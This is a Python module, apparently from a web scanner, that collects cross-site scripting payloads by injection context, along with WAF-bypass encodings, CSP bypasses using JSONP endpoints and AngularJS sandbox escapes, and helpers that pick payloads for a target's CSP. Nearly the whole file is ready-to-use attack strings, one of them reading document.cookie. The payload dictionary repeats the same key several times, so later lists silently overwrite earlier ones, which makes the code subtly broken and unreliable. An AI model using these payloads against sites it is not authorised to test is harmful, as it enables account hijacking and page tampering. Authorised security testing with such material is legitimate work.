"""
WORLD'S MOST POWERFUL XSS PAYLOADS COLLECTION
Standard XSS payloads with context-awareness, WAF bypass, and DOM-based detection
"""

class XSSContext:
    """XSS injection contexts"""
    HTML = "html"
    ATTRIBUTE = "attribute"
    SCRIPT = "script"
    STYLE = "style"
    URL = "url"
    JSON = "json"
    UNKNOWN = "unknown"


class XSSType:
    """XSS vulnerability types"""
    REFLECTED = "reflected"
    STORED = "stored"
    DOM_BASED = "dom"
    UNIVERSAL = "universal"


# ============================================================================
# ENTERPRISE-GRADE XSS PAYLOADS (100+ payloads)
# ============================================================================

ADVANCED_XSS_PAYLOADS = {
    # ==================== REFLECTED XSS (Basic) ====================
    XSSContext.HTML: [
        # Classic vectors
        "<script>alert(1)</script>",
        "<script>alert('XSS')</script>",
        "<script>alert(document.domain)</script>",
        "<img src=x onerror=alert(1)>",
        "<img src=x onerror=alert(document.cookie)>",
        "<svg onload=alert(1)>",
        "<svg/onload=alert('XSS')>",
        "<body onload=alert(1)>",
        "<iframe src=javascript:alert(1)>",
        
        # Event handlers
        "<img src=x onmouseover=alert(1)>",
        "<img src=x onfocus=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "<select onfocus=alert(1) autofocus>",
        "<textarea onfocus=alert(1) autofocus>",
        "<keygen onfocus=alert(1) autofocus>",
        "<video><source onerror=alert(1)>",
        "<audio src=x onerror=alert(1)>",
        
        # Polyglot payloads (work in multiple contexts)
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//\\x3e",
        "\"><svg/onload=alert(1)//",
        "'-alert(1)-'",
        
        # HTML5 vectors
        "<details open ontoggle=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<meter onmouseover=alert(1)>2</meter>",
        "<object data=javascript:alert(1)>",
        "<embed src=javascript:alert(1)>",
        
        # Obfuscated vectors
        "<img src=x onerror=\\u0061\\u006C\\u0065\\u0072\\u0074(1)>",
        "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
        "<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>",
    ],
    
    # ==================== ATTRIBUTE CONTEXT ====================
    XSSContext.ATTRIBUTE: [
        # Breaking out of attributes
        "\" onload=alert(1) x=\"",
        "' onload=alert(1) x='",
        "\" onfocus=alert(1) autofocus x=\"",
        "' onfocus=alert(1) autofocus x='",
        
        # Without quotes
        " autofocus onfocus=alert(1) x=",
        " onmouseover=alert(1) x=",
        
        # Event handler injection
        "\" oncut=alert(1) x=\"",
        "' oncopy=alert(1) x='",
        "\" onpaste=alert(1) x=\"",
        
        # Breaking href/src
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    ],
    
    # ==================== SCRIPT CONTEXT ====================
    XSSContext.SCRIPT: [
        # Breaking out of script tags
        "</script><img src=x onerror=alert(1)>",
        "</script><script>alert(1)</script>",
        "'-alert(1)-'",
        "\";alert(1)//",
        "';alert(1)//",
        
        # Template literals
        "${alert(1)}",
        "`${alert(1)}`",
        
        # Comments bypass
        "*/-alert(1)//",
        "*/alert(1)/*",
    ],
    
    # ==================== SVG & XML ===================
    XSSContext.HTML: [
        # SVG vectors (powerful!)
        "<svg><script>alert(1)</script></svg>",
        "<svg><script>alert&#40;1&#41;</script></svg>",
        "<svg><script>&#97;lert(1)</script></svg>",
        "<svg><script href=data:,alert(1) />",
        "<svg><set attributeName=xlink:href to=javascript:alert(1)/>",
        "<svg><animate onbegin=alert(1)>",
        
        # Math/MathML
        "<math><mi//xlink:href=\"data:x,<script>alert(1)</script>\">",
        "<math><mtext><script>alert(1)</script></mtext></math>",
    ],
    
    # ==================== WAF BYPASS TECHNIQUES ====================
    XSSContext.HTML: [
        # Case manipulation
        "<ScRiPt>alert(1)</sCrIpT>",
        "<IMG SRC=x ONERROR=alert(1)>",
        
        # Encoding variations
        "<img src=x onerror=\\u0061lert(1)>",  # Unicode
        "<img src=x onerror=\\x61lert(1)>",  # Hex
        "<img src=x onerror=&#97;lert(1)>",  # HTML entities
        
        # NULL bytes & newlines
        "<img src=x onerror=a\\u0000lert(1)>",
        "<img src=x onerror=al\\nert(1)>",
        "<img src=x onerror=al\\rert(1)>",
        
        # Comments injection
        "<img src=x onerror=a/**/lert(1)>",
        "<img/src=x/onerror=alert(1)>",
        "<img src=x o\\nnerror=alert(1)>",
        
        # Double encoding
        "%3Cscript%3Ealert(1)%3C/script%3E",
        "%253Cscript%253Ealert(1)%253C/script%253E",
        
        # Mixed encoding  
        "<scrip\\x74>alert(1)</scrip\\x74>",
        "<scr\\u0069pt>alert(1)</scr\\u0069pt>",
    ],
    
    # ==================== DOM-BASED XSS ====================
    "dom": [
        # Location-based
        "#<img src=x onerror=alert(1)>",
        "#<script>alert(1)</script>",
        "javascript:alert(1)",
        
        # jQuery selectors
        "$('body').html('<img src=x onerror=alert(1)>')",
        
        # DOM clobbering
        "<form name=window><input name=document></form>",
        "<img name=x><img name=x src=x onerror=alert(1)>",
    ],
    
    # ==================== CSP BYPASS ====================
    XSSContext.HTML: [
        # JSONP endpoints
        "<script src=//www.google.com/complete/search?client=chrome&jsonp=alert(1)>",
        
        # base tag
        "<base href=javascript:alert(1)//>",
        
        # Link prefetch
        "<link rel='prefetch' href=javascript:alert(1)>",
        
        # Import maps
        "<script type=importmap>{\"imports\":{\"x\":\"data:text/javascript,alert(1)\"}}</script><script type=module>import'x'</script>",
    ],
    
    # ==================== ADVANCED/EXOTIC ====================
    XSSContext.HTML: [
        # XML injection
        "<?xml version=\"1.0\"?><root><![CDATA[<]]>script<![CDATA[>]]>alert(1)<![CDATA[<]]>/script<![CDATA[>]]></root>",
        
        # Meta refresh
        "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert(1)\">",
        
        # Form action
        "<form action=javascript:alert(1)><input type=submit>",
        
        # Server-Side Template Injection as XSS
        "{{alert(1)}}",
        "${alert(1)}",
        "#{alert(1)}",
        
        # AngularJS (if present)
        "{{constructor.constructor('alert(1)')()}}",
        "{{$on.constructor('alert(1)')()}}",
        
        # Vue.js
        "{{_c.constructor('alert(1)')()}}",
    ],
}

# ============================================================================
# DOM XSS SOURCES & SINKS
# ============================================================================

DOM_XSS_SOURCES = [
    "location.href",
    "location.hash",
    "location.search",
    "document.URL",
    "document.documentURI",
    "document.baseURI",
    "document.referrer",
    "window.name",
    "document.cookie",
    "localStorage",
    "sessionStorage",
]

DOM_XSS_SINKS = [
    "eval()",
    "setTimeout()",
    "setInterval()",
    "Function()",
    "innerHTML",
    "outerHTML",
    "document.write()",
    "document.writeln()",
    "location",
    "location.href",
    "location.assign()",
    "location.replace()",
]

# ============================================================================
# CSP BYPASS TECHNIQUES
# ============================================================================

CSP_BYPASS_PAYLOADS = [
    # JSONP endpoints for CSP bypass
    "<script src=https://www.google.com/complete/search?client=chrome&q=x&jsonp=alert></script>",
    "<script src=https://accounts.google.com/o/oauth2/revoke?callback=alert(1)></script>",
    
    # AngularJS (older versions) CSP bypass
    "<div ng-app ng-csp><div ng-controller='constructor.constructor(\"alert(1)\")()'></div></div>",
    
    # Using allowed domains
    "<script src=//ajax.googleapis.com/ajax/libs/angularjs/1.0.1/angular.js></script><div ng-app ng-csp>{{$on.constructor('alert(1)')()}}</div>",
]


def get_payloads_for_context(context: str, max_payloads: int = None):
    """Get XSS payloads optimized for a specific context"""
    payloads = ADVANCED_XSS_PAYLOADS.get(context, ADVANCED_XSS_PAYLOADS.get(XSSContext.HTML, []))
    
    if max_payloads:
        return payloads[:max_payloads]
    return payloads


def get_all_payloads(max_payloads: int = None):
    """Get all XSS payloads"""
    all_payloads = []
    for context_payloads in ADVANCED_XSS_PAYLOADS.values():
        all_payloads.extend(context_payloads)
    
    # Remove duplicates while preserving order
    seen = set()
    unique_payloads = []
    for p in all_payloads:
        if p not in seen:
            seen.add(p)
            unique_payloads.append(p)
    
    if max_payloads:
        return unique_payloads[:max_payloads]
    return unique_payloads


def get_waf_bypass_payloads():
    """Get WAF bypass specific payloads"""
    return [p for p in get_all_payloads() if any(x in p.lower() for x in ['\\u', '\\x', '/**/', '%'])]


def get_dom_xss_payloads():
    """Get DOM-based XSS payloads"""
    return ADVANCED_XSS_PAYLOADS.get("dom", [])


def filter_by_csp(payloads, csp_header: str):
    """Filter payloads that might work given CSP header"""
    if not csp_header:
        return payloads
    
    # If CSP allows unsafe-inline, most payloads work
    if "unsafe-inline" in csp_header:
        return payloads
    
    # If strict CSP, return only bypass payloads
    if "script-src" in csp_header and "unsafe-inline" not in csp_header:
        return CSP_BYPASS_PAYLOADS
    
    return payloads
